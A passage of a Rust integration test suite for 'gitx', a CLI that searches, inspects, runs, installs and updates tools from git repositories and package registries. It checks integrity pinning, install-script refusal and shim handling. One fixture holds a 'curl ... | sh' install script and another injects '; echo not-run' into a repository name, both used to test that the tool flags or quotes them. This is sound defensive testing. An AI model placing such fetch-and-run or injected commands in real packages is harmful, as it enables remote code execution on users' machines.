        "Inspect: gitx inspect github:acme/tool@main",
    );
    assert_remote_catalog_search(
        "gitlab",
        "GITX_GITLAB_API",
        r#"[{"path_with_namespace":"acme/tool","description":"GitLab tool","web_url":"https://gitlab.com/acme/tool","default_branch":"main","last_activity_at":"2026-08-20T12:00:00Z","star_count":7,"forks_count":1,"archived":false}]"#,
        "Source: GitLab repository",
        "Inspect: gitx inspect gitlab:acme/tool@main",
    );
    assert_remote_catalog_search(
        "codeberg",
        "GITX_CODEBERG_API",
        r#"{"data":[{"full_name":"acme/tool","description":"Codeberg tool","html_url":"https://codeberg.org/acme/tool","default_branch":"main","updated_at":"2026-08-20T12:00:00Z","stars_count":5,"forks_count":1,"language":"Rust","archived":false}]}"#,
        "Source: Codeberg repository",
        "Inspect: gitx inspect codeberg:acme/tool@main",
    );
    assert_remote_catalog_search(
        "aur",
        "GITX_AUR_RPC",
        r#"{"type":"search","version":5,"resultcount":1,"results":[{"Name":"acme-tool","Version":"1.2.3-1","Description":"AUR tool","URL":"https://example.test/acme-tool","NumVotes":5,"Popularity":1.25,"OutOfDate":null,"Maintainer":"acme","LastModified":1}]}"#,
        "Source: Arch User Repository",
        "Open: https://aur.archlinux.org/packages/acme-tool",
    );
    assert_remote_catalog_search(
        "bun",
        "BUN_CONFIG_REGISTRY",
        r#"{"objects":[{"package":{"name":"acme-tool","version":"1.2.3","description":"Bun registry tool"},"score":{"final":0.9}}]}"#,
        "Source: Bun registry",
        "Run: bunx acme-tool@1.2.3 -- <args>",
    );
}

#[test]
fn catalog_actions_quote_untrusted_provider_values() {
    let (endpoint, server) = serve_json_once(
        r#"{"items":[{"full_name":"acme/tool; echo not-run","description":null,"html_url":"https://github.com/acme/tool","default_branch":"main","updated_at":null,"stargazers_count":0,"forks_count":0,"language":null,"archived":false}]}"#
            .to_string(),
    );

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_GITHUB_API", endpoint)
        .args(["search", "tool", "--source", "github", "--details", "1"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Inspect: gitx inspect 'github:acme/tool; echo not-run@main'",
        ));

    server.join().unwrap();
}

#[test]
fn bun_search_uses_the_scoped_project_registry_without_exposing_its_token() {
    let project = tempfile::tempdir().unwrap();
    let (registry, server) = serve_json_once(
        r#"{"objects":[{"package":{"name":"@team/tool","version":"1.2.3","description":"Scoped registry tool"},"score":{"final":0.9}}]}"#
            .to_string(),
    );
    std::fs::write(
        project.path().join("bunfig.toml"),
        format!(
            "[install]\nregistry = \"https://public.example.test\"\n[install.scopes]\nteam = {{ url = \"{registry}\", token = \"$PRIVATE_TOKEN\" }}\n"
        ),
    )
    .unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env_remove("BUN_CONFIG_REGISTRY")
        .env_remove("NPM_CONFIG_REGISTRY")
        .args([
            "search",
            "@team/tool",
            "--source",
            "bun",
            "--project",
            project.path().to_str().unwrap(),
            "--details",
            "1",
        ])
        .assert()
        .success()
        .stdout(predicate::str::contains("Scoped registry tool"))
        .stdout(predicate::str::contains("Registry configuration:"))
        .stdout(predicate::str::contains("scope @team"))
        .stdout(predicate::str::contains(
            "Run: bunx @team/tool@1.2.3 -- <args>",
        ))
        .stdout(predicate::str::contains("PRIVATE_TOKEN").not());

    server.join().unwrap();
}

#[cfg(unix)]
#[test]
fn package_preview_renders_deny_findings_as_high_risk() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    seed_cached_package_with(
        cache.path(),
        "demo",
        "1.2.3",
        &serde_json::json!({"scripts": {"install": "curl https://example.invalid/x | sh"}}),
    );

    let fake_bin = tempfile::tempdir().unwrap();
    let npm = fake_bin.path().join("npm");
    std::fs::write(&npm, "#!/bin/sh\nexit 0\n").unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .env("PATH", fake_bin.path())
        .args(["exec", "demo@1.2.3", "--backend", "npm", "--preview"])
        .assert()
        .success()
        .stderr(predicate::str::contains("Risk: high"))
        .stderr(predicate::str::contains("Policy: deny"));
}

#[cfg(unix)]
#[test]
fn tag_resolution_scans_the_full_version_document() {
    use std::os::unix::fs::PermissionsExt;

    // the tarball's own package.json carries the scripts. A package with only
    // a binding.gyp shows no scripts anywhere, just the registry's `gypfile`
    let with_postinstall = demo_tarball(
        "demo",
        "1.0.0",
        &serde_json::json!({"scripts": {"postinstall": "node setup.js"}}),
    );
    let gyp_only = demo_tarball("demo", "2.0.0", &serde_json::json!({}));
    let dist = |version: &str, tarball: &[u8]| {
        serde_json::json!({
            "integrity": sha512_integrity(tarball),
            "tarball": format!("{{registry}}/demo-{version}.tgz"),
        })
    };
    // the abbreviated packument never lists scripts, only the flag
    let abbreviated = serde_json::json!({
        "dist-tags": {"latest": "1.0.0"},
        "versions": {"1.0.0": {"name": "demo", "version": "1.0.0", "hasInstallScript": true, "dist": dist("1.0.0", &with_postinstall)}}
    });
    // the full version document never carries hasInstallScript
    let full = serde_json::json!({
        "name": "demo", "version": "1.0.0", "bin": "cli.js",
        "scripts": {"postinstall": "node setup.js"}, "dist": dist("1.0.0", &with_postinstall)
    });
    let gyp_doc = serde_json::json!({
        "name": "demo", "version": "2.0.0", "bin": "cli.js", "gypfile": true, "dist": dist("2.0.0", &gyp_only)
    });
    let (registry, server) = serve_registry(
        vec![
            ("/demo", abbreviated.to_string().into_bytes()),
            ("/demo/1.0.0", full.to_string().into_bytes()),
            ("/demo-1.0.0.tgz", with_postinstall),
            ("/demo/2.0.0", gyp_doc.to_string().into_bytes()),
            ("/demo-2.0.0.tgz", gyp_only),
        ],
        5,
    );
    let cache = tempfile::tempdir().unwrap();
    let fake_bin = tempfile::tempdir().unwrap();
    let npm = fake_bin.path().join("npm");
    std::fs::write(&npm, "#!/bin/sh\nexit 0\n").unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();
    let gitx = |spec: &str| {
        let mut command = Command::cargo_bin("gitx").unwrap();
        command
            .env("GITX_CACHE_DIR", cache.path())
            .env("GITX_NPM_REGISTRY", &registry)
            .env("PATH", fake_bin.path())
            .args(["exec", spec, "--backend", "npm", "--preview"]);
        command
    };

    gitx("demo")
        .assert()
        .success()
        .stderr(predicate::str::contains(
            "`demo@1.0.0` declares install lifecycle scripts: postinstall",
        ));
    gitx("demo@2.0.0")
        .assert()
        .success()
        .stderr(predicate::str::contains(
            "`demo@2.0.0` builds a native addon on install: npm runs `node-gyp rebuild` (gypfile)",
        ));

    assert_eq!(
        server.join().unwrap(),
        [
            "/demo",
            "/demo/1.0.0",
            "/demo-1.0.0.tgz",
            "/demo/2.0.0",
            "/demo-2.0.0.tgz"
        ]
    );
    let cached =
        std::fs::read_to_string(cache.path().join("npm/versions/demo/1.0.0.json")).unwrap();
    assert!(cached.contains("postinstall"), "{cached}");
}

#[cfg(unix)]
#[test]
fn an_integrity_pin_refuses_a_registry_that_now_serves_other_bytes() {
    use std::os::unix::fs::PermissionsExt;

    let swapped = demo_tarball(
        "demo",
        "1.2.3",
        &serde_json::json!({"description": "swapped"}),
    );
    let doc = serde_json::json!({
        "name": "demo", "version": "1.2.3", "bin": "cli.js",
        "dist": {"integrity": sha512_integrity(&swapped), "tarball": "{registry}/demo-1.2.3.tgz"}
    });
    let (registry, server) = serve_registry(vec![("/demo/1.2.3", doc.to_string().into_bytes())], 1);
    let cache = tempfile::tempdir().unwrap();
    let fake_bin = tempfile::tempdir().unwrap();
    let npm = fake_bin.path().join("npm");
    std::fs::write(&npm, "#!/bin/sh\ntouch \"$CAPTURE\"\n").unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();
    let capture = cache.path().join("npm-ran");

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_NPM_REGISTRY", &registry)
        .env("PATH", fake_bin.path())
        .env("CAPTURE", &capture)
        .args([
            "exec",
            demo_pin().trim_start_matches("npm:"),
            "--backend",
            "npm",
            "--yes",
        ])
        .assert()
        .failure()
        .stderr(predicate::str::contains("but it is pinned to"));

    assert_eq!(server.join().unwrap(), ["/demo/1.2.3"]);
    assert!(!capture.exists());
}

#[cfg(unix)]
#[test]
fn npm_execution_ignores_project_config_and_pins_the_registry() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    let integrity = seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_cached_package_with(
        cache.path(),
        "hooked",
        "1.0.0",
        &serde_json::json!({"scripts": {"postinstall": "node setup.js"}}),
    );
    let project = tempfile::tempdir().unwrap();
    let fake_bin = tempfile::tempdir().unwrap();
    let capture = project.path().join("captured");
    let npm = fake_bin.path().join("npm");
    std::fs::write(
        &npm,
        "#!/bin/sh\nif [ \"$1\" = --version ]; then echo 12.2.1; exit 0; fi\nif [ \"$1\" = config ]; then printf '%s\\n' \"$FAKE_PREFIX\"; exit 0; fi\nprintf '%s\\n' \"$@\" > \"$CAPTURE\"\n",
    )
    .unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();
    let global_prefix = tempfile::tempdir().unwrap();
    let gitx_spec = |spec: &str, cwd: &std::path::Path| {
        let mut command = Command::cargo_bin("gitx").unwrap();
        command
            .current_dir(cwd)
            .env("FAKE_PREFIX", global_prefix.path())
            .env("GITX_CACHE_DIR", cache.path())
            .env("PATH", fake_bin.path())
            .env("CAPTURE", &capture)
            .args(["exec", spec, "--backend", "npm", "--yes"]);
        command
    };
    let gitx = |cwd: &std::path::Path| gitx_spec("demo@1.2.3", cwd);

    gitx(project.path()).assert().success();
    let args = std::fs::read_to_string(&capture).unwrap();
    // the project moves to the user's own global prefix, never the cwd
    let prefix = args
        .lines()
        .find_map(|arg| arg.strip_prefix("--prefix="))
        .expect("npm must get an explicit prefix");
    assert_eq!(std::path::Path::new(prefix), global_prefix.path());
    // npm runs the verified copy, never a registry spec it would fetch again
    let tarball = cache
        .path()
        .join("npm/tarballs")
        .join(format!("sha512-{}.tgz", integrity_hex(&integrity)));
    for expected in [
        "--registry=https://registry.npmjs.org/".to_string(),
        "--ignore-scripts".to_string(),
        format!("--package={}", tarball.display()),
    ] {
        assert!(
            args.lines().any(|arg| arg == expected),
            "{expected} missing from {args}"
        );
    }

    // install scripts are skipped, so a package that needs its own is
    // refused before npm runs at all
    std::fs::remove_file(&capture).unwrap();
    gitx_spec("hooked@1.0.0", project.path())
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "refusing to run hooked@1.0.0 (postinstall) without its install scripts",
        ));
    assert!(!capture.exists());

    // npm puts node_modules/.bin of the cwd and its parents first on the
    // tool's PATH, so a planted runtime there would replace the real one
    let bin = project.path().join("node_modules/.bin");
    std::fs::create_dir_all(&bin).unwrap();
    let ordinary = bin.join("prettier");
    std::fs::write(&ordinary, "#!/bin/sh\n").unwrap();
    std::fs::set_permissions(&ordinary, std::fs::Permissions::from_mode(0o755)).unwrap();
    let nested = project.path().join("packages/app");
    std::fs::create_dir_all(&nested).unwrap();
    gitx(&nested).assert().success();
    std::fs::remove_file(&capture).unwrap();

    let planted = bin.join("node");
    std::fs::write(&planted, "#!/bin/sh\n").unwrap();
    std::fs::set_permissions(&planted, std::fs::Permissions::from_mode(0o755)).unwrap();
    gitx(&nested)
        .assert()
        .failure()
        .stderr(predicate::str::contains(planted.display().to_string()));
    assert!(!capture.exists());
}

#[cfg(unix)]
#[test]
fn pnpm_execution_keeps_dlx_cache_and_store_inside_gitx_cache() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    let integrity = seed_cached_package(cache.path(), "demo", "1.2.3");
    let fake_bin = tempfile::tempdir().unwrap();
    let capture = tempfile::NamedTempFile::new().unwrap();
    let pnpm = fake_bin.path().join("pnpm");
    std::fs::write(
        &pnpm,
        "#!/bin/sh\n{\n  printf 'cache=%s\\n' \"$pnpm_config_cache_dir\"\n  printf 'store=%s\\n' \"$pnpm_config_store_dir\"\n  printf 'args=%s\\n' \"$*\"\n} > \"$CAPTURE\"\n",
    )
    .unwrap();
    std::fs::set_permissions(&pnpm, std::fs::Permissions::from_mode(0o755)).unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("PATH", fake_bin.path())
        .env("CAPTURE", capture.path())
        .args(["exec", "demo@1.2.3", "--backend", "pnpm", "--yes"])
        .assert()
        .success();

    let backend_cache = cache.path().join("npm/backend-cache");
    let captured = std::fs::read_to_string(capture.path()).unwrap();
    let (cache_line, rest) = captured.split_once('\n').unwrap();
    // the dlx cache is per registry, the content-addressed store is shared
    assert!(
        cache_line.starts_with(&format!(
            "cache={}/",
            backend_cache.join("registries").display()
        )),
        "{cache_line}"
    );
    assert_eq!(
        rest,
        format!(
            "store={}\nargs=--dir {} --config.registry=https://registry.npmjs.org/ --config.ignore-scripts=true dlx {}\n",
            backend_cache.join("pnpm-store").display(),
            backend_cache.join("pnpm-project").display(),
            cache
                .path()
                .join("npm/tarballs")
                .join(format!("sha512-{}.tgz", integrity_hex(&integrity)))
                .display(),
        )
    );
}

#[cfg(all(unix, target_os = "linux"))]
#[test]
fn package_platform_mismatch_is_visible_in_preview_and_blocks_execution() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    seed_cached_package_with(
        cache.path(),
        "demo",
        "1.2.3",
        &serde_json::json!({"os": ["!linux"]}),
    );

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["inspect", "npm:demo@1.2.3"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Compatibility: incompatible"))
        .stdout(predicate::str::contains("Platform constraints: OS: !linux"))
        .stdout(predicate::str::contains("Policy: deny"));

    let fake_bin = tempfile::tempdir().unwrap();
    let npm = fake_bin.path().join("npm");
    std::fs::write(&npm, "#!/bin/sh\nexit 0\n").unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("PATH", fake_bin.path())
        .args(["exec", "demo@1.2.3", "--backend", "npm", "--preview"])
        .assert()
        .success()
        .stderr(predicate::str::contains("Compatibility: incompatible"))
        .stderr(predicate::str::contains("Policy: deny"));

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("PATH", fake_bin.path())
        .args(["exec", "demo@1.2.3", "--backend", "npm", "--yes"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "refusing to run package(s) that exclude this host",
        ));
}

#[cfg(unix)]
#[test]
fn installed_shim_forwards_arguments_to_the_pinned_target() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    // install with a copy of gitx, then swap the copy for a recorder: the shim
    // has to call the gitx that wrote it, not whatever `gitx` is on PATH
    let gitx_dir = tempfile::tempdir().unwrap();
    let gitx = gitx_dir.path().join("gitx");
    // a hard link, because exec of a freshly copied binary races with other
    // tests forking (ETXTBSY)
    let built = assert_cmd::cargo::cargo_bin("gitx");
    if std::fs::hard_link(&built, &gitx).is_err() {
        std::fs::copy(&built, &gitx).unwrap();
    }

    Command::new(&gitx)
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["install", "demo@1.2.3"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Pinned: npm:demo@1.2.3"));

    std::fs::remove_file(&gitx).unwrap();
    std::fs::write(&gitx, "#!/bin/sh\nprintf '%s\\n' \"$@\" > \"$CAPTURE\"\n").unwrap();
    std::fs::set_permissions(&gitx, std::fs::Permissions::from_mode(0o755)).unwrap();
    let capture = home.path().join("captured-args");

    let status = std::process::Command::new(home.path().join("bin/demo"))
        .args(["hello", "two words"])
        .env("CAPTURE", &capture)
        .status()
        .unwrap();

    assert!(status.success());
    assert_eq!(
        std::fs::read_to_string(capture).unwrap(),
        format!(
            "exec\n{}\n--yes\n--\nhello\ntwo words\n",
            demo_pin().trim_start_matches("npm:")
        )
    );
}

#[cfg(unix)]
#[test]
fn install_can_use_a_custom_shim_name() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["install", "demo@1.2.3", "--as", "demo-tool"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Installed demo-tool"));

    assert!(home.path().join("bin/demo-tool").is_file());
    assert!(home.path().join("installed/demo-tool.json").is_file());
    assert!(!home.path().join("bin/demo").exists());
}

#[cfg(unix)]
#[test]
fn git_install_with_warnings_needs_consent_before_writing() {
    let repo = tempfile::tempdir().unwrap();
    let remote = git_tool_remote(
        repo.path(),
        "schema = 1\nname = \"warned-tool\"\nruntime = \"shell\"\nentry = \"run.sh\"\n",
        "run.sh",
        "exit 0\n",
    );
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    let install = |extra: &[&str]| {
        let mut command = Command::cargo_bin("gitx").unwrap();
        command
            .env("GITX_CACHE_DIR", cache.path())
            .env("GITX_HOME", home.path())
            .args(["install", &format!("{remote}@main")])
            .args(extra);
        command
    };

    install(&[])
        .assert()
        .failure()
        .stderr(predicate::str::contains("GitX install preflight"))
        .stderr(predicate::str::contains("Shell entrypoints are high risk"))
        .stderr(predicate::str::contains(
            "refusing to install without confirmation; pass --yes",
        ));
    assert!(!home.path().join("bin/warned-tool").exists());
    assert!(!home.path().join("installed/warned-tool.json").exists());

    install(&["--yes"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Installed warned-tool"));
    assert!(home.path().join("bin/warned-tool").is_file());
}

#[cfg(unix)]
#[test]
fn free_text_with_line_breaks_and_joiners_runs_and_installs() {
    let repo = tempfile::tempdir().unwrap();
    let manifest = "schema = 1\nname = \"text-tool\"\ndescription = \"\"\"two\nlines \u{1f468}\u{200d}\u{1f469} \u{0645}\u{06cc}\u{200c}\u{062e}\"\"\"\nruntime = \"shell\"\nentry = \"run.sh\"\n[metadata]\nnotes = \"a\\tb\"\n";
    let remote = git_tool_remote(repo.path(), manifest, "run.sh", "echo text-tool ran\n");
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    let gitx = |args: &[&str]| {
        let mut command = Command::cargo_bin("gitx").unwrap();
        command
            .env("GITX_CACHE_DIR", cache.path())
            .env("GITX_HOME", home.path())
            .args(args);
        command
    };

    gitx(&[
        "run",
        &repo.path().join("work").display().to_string(),
        "--yes",
    ])
    .assert()
    .success()
    .stdout(predicate::str::contains("text-tool ran"));
    gitx(&["install", &format!("{remote}@main"), "--yes"])
        .assert()
        .success();
    gitx(&[
        "search",
        "text-tool",
        "--source",
        "installed",
        "--details",
        "1",
    ])
    .assert()
    .success()
    .stdout(predicate::str::contains("two lines \u{1f468}\u{1f469}"))
    .stdout(predicate::str::contains("a b"));
}

#[cfg(unix)]
#[test]
fn an_annotated_tag_resolves_through_the_named_ref_fallback() {
    let repo = tempfile::tempdir().unwrap();
    let remote = git_tool_remote(
        repo.path(),
        "schema = 1\nname = \"tagged-tool\"\nruntime = \"shell\"\nentry = \"run.sh\"\n",
        "run.sh",
        "echo tagged\n",
    );
    // the tagged commit stops being a branch tip, so a protocol v0 server
    // refuses to send it by hash and gitx has to fetch the tag instead
    let work = repo.path().join("work");
    git(&work, &["tag", "--annotate", "v1", "--message", "v1"]);
    std::fs::write(work.join("run.sh"), "echo moved on\n").unwrap();
    git(&work, &["commit", "--quiet", "--all", "--message", "next"]);
    git(
        &work,
        &["push", "--quiet", "--tags", "../remote.git", "main"],
    );
    let cache = tempfile::tempdir().unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GIT_CONFIG_COUNT", "1")
        .env("GIT_CONFIG_KEY_0", "protocol.version")
        .env("GIT_CONFIG_VALUE_0", "0")
        .args(["run", "--yes", &format!("{remote}@v1")])
        .assert()
        .success()
        .stdout("tagged\n");
}

#[test]
fn install_rejects_an_invalid_custom_name_before_source_resolution() {
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .args(["install", "demo@1.2.3", "--as", "../not-a-tool"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("invalid installed tool name"));
}

#[cfg(unix)]
#[test]
fn update_check_resolves_without_changing_an_installed_pin() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.2");
    let record_path = home.path().join("installed/demo-tool.json");
    let before = std::fs::read(&record_path).unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "demo-tool", "--check"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Current: npm:demo@1.2.2"))
        .stdout(predicate::str::contains("Resolved: npm:demo@1.2.3"))
        .stdout(predicate::str::contains(
            "Action: would replace the pinned target",
        ));

    assert_eq!(std::fs::read(&record_path).unwrap(), before);
}

#[cfg(unix)]
#[test]
fn update_replaces_the_pin_and_preserves_the_installed_name() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.2");
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "demo-tool"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Updated pin: npm:demo@1.2.3"));

    let record: serde_json::Value = serde_json::from_slice(
        &std::fs::read(home.path().join("installed/demo-tool.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(record["name"], "demo-tool");
    assert_eq!(record["pinned"], demo_pin());
    assert!(
        std::fs::read_to_string(home.path().join("bin/demo-tool"))
            .unwrap()
            .contains(&format!(
                " exec '{}' --yes",
                demo_pin().trim_start_matches("npm:")
            ))
    );
}

#[cfg(unix)]
#[test]
fn update_refreshes_metadata_without_rewriting_an_unchanged_shim() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", &demo_pin());
    let shim_path = home.path().join("bin/demo-tool");
    let shim_before = std::fs::read(&shim_path).unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "demo-tool"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Description: <none> -> hermetic CLI fixture",
        ))
        .stdout(predicate::str::contains("Updated metadata."));

    assert_eq!(std::fs::read(&shim_path).unwrap(), shim_before);
    let record: serde_json::Value = serde_json::from_slice(
        &std::fs::read(home.path().join("installed/demo-tool.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(record["description"], "hermetic CLI fixture");
}

#[cfg(unix)]
#[test]
fn update_repairs_a_stale_shim_when_the_record_pin_is_current() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", &demo_pin());
    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "demo-tool"])
        .assert()
        .success();
    let shim_path = home.path().join("bin/demo-tool");
    std::fs::write(
        &shim_path,
        "#!/bin/sh\n# generated by gitx install; do not edit\nexec gitx exec 'demo@1.2.2' --yes -- \"$@\"\n",
    )
    .unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "demo-tool", "--check"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "Shim: out of sync -> matches resolved pin",
        ))
        .stdout(predicate::str::contains("would repair the installed shim"));
    assert!(
        std::fs::read_to_string(&shim_path)
            .unwrap()
            .contains("demo@1.2.2")
    );

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "demo-tool"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Repaired installed shim."));
    assert!(
        std::fs::read_to_string(&shim_path)
            .unwrap()
            .contains(demo_pin().trim_start_matches("npm:"))
    );
}

#[cfg(unix)]
#[test]
fn update_adds_the_integrity_to_an_older_npm_pin_without_asking() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    // records from before registry pins named their bytes only in `integrity`
    seed_fully_resolved_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", "npm:demo@1.2.3");

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "demo-tool"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Updated pin").not())
        .stdout(predicate::str::contains("Repaired installed shim."));

    let record: serde_json::Value = serde_json::from_slice(
        &std::fs::read(home.path().join("installed/demo-tool.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(record["pinned"], demo_pin());
    assert!(
        std::fs::read_to_string(home.path().join("bin/demo-tool"))
            .unwrap()
            .contains(demo_pin().trim_start_matches("npm:"))
    );
}

#[cfg(unix)]
#[test]
fn update_refuses_to_replace_a_custom_shim() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", &demo_pin());
    let shim_path = home.path().join("bin/demo-tool");
    let custom = "#!/bin/sh\necho custom\n";
    std::fs::write(&shim_path, custom).unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "demo-tool"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "refusing to replace modified installed shim",
        ));
    assert_eq!(std::fs::read_to_string(&shim_path).unwrap(), custom);
}

#[cfg(unix)]
#[test]
fn update_restores_executable_permissions_to_a_generated_shim() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(home.path(), "demo-tool", "npm:demo@1.2.3", &demo_pin());
    let shim_path = home.path().join("bin/demo-tool");
    std::fs::set_permissions(&shim_path, std::fs::Permissions::from_mode(0o644)).unwrap();

    Command::cargo_bin("gitx")
        .unwrap()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "demo-tool"])
        .assert()
        .success()
        .stdout(predicate::str::contains("Repaired installed shim."));
    assert_eq!(
        std::fs::metadata(&shim_path).unwrap().permissions().mode() & 0o777,
        0o755
    );
}

#[cfg(unix)]
#[test]
fn update_missing_tool_fails_cleanly() {
    let home = tempfile::tempdir().unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_HOME", home.path())
        .args(["update", "missing-tool"])
        .assert()
        .failure()
        .stderr(predicate::str::contains("`missing-tool` is not installed"));
}

#[cfg(unix)]
#[test]
fn update_all_updates_stale_tools_and_reports_a_summary() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(
        home.path(),
        "demo-stale",
        "npm:demo@1.2.3",
        "npm:demo@1.2.2",
    );
    seed_fully_resolved_npm_tool(home.path(), "demo-fresh", "npm:demo@1.2.3", &demo_pin());
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "--all"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "demo-stale: updated npm:demo@1.2.2 -> npm:demo@1.2.3",
        ))
        .stdout(predicate::str::contains("demo-fresh: up to date"))
        .stdout(predicate::str::contains(
            "Summary: 2 checked, 1 updated, 0 failed",
        ));

    let record: serde_json::Value = serde_json::from_slice(
        &std::fs::read(home.path().join("installed/demo-stale.json")).unwrap(),
    )
    .unwrap();
    assert_eq!(record["pinned"], demo_pin());
}

#[cfg(unix)]
#[test]
fn update_all_check_reports_would_update_without_writing() {
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_installed_npm_tool(
        home.path(),
        "demo-stale",
        "npm:demo@1.2.3",
        "npm:demo@1.2.2",
    );
    let record_path = home.path().join("installed/demo-stale.json");
    let before = std::fs::read(&record_path).unwrap();
    let mut command = Command::cargo_bin("gitx").unwrap();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_HOME", home.path())
        .args(["update", "--all", "--check"])
        .assert()
        .success()
        .stdout(predicate::str::contains(
            "demo-stale: would update npm:demo@1.2.2 -> npm:demo@1.2.3",
        ))
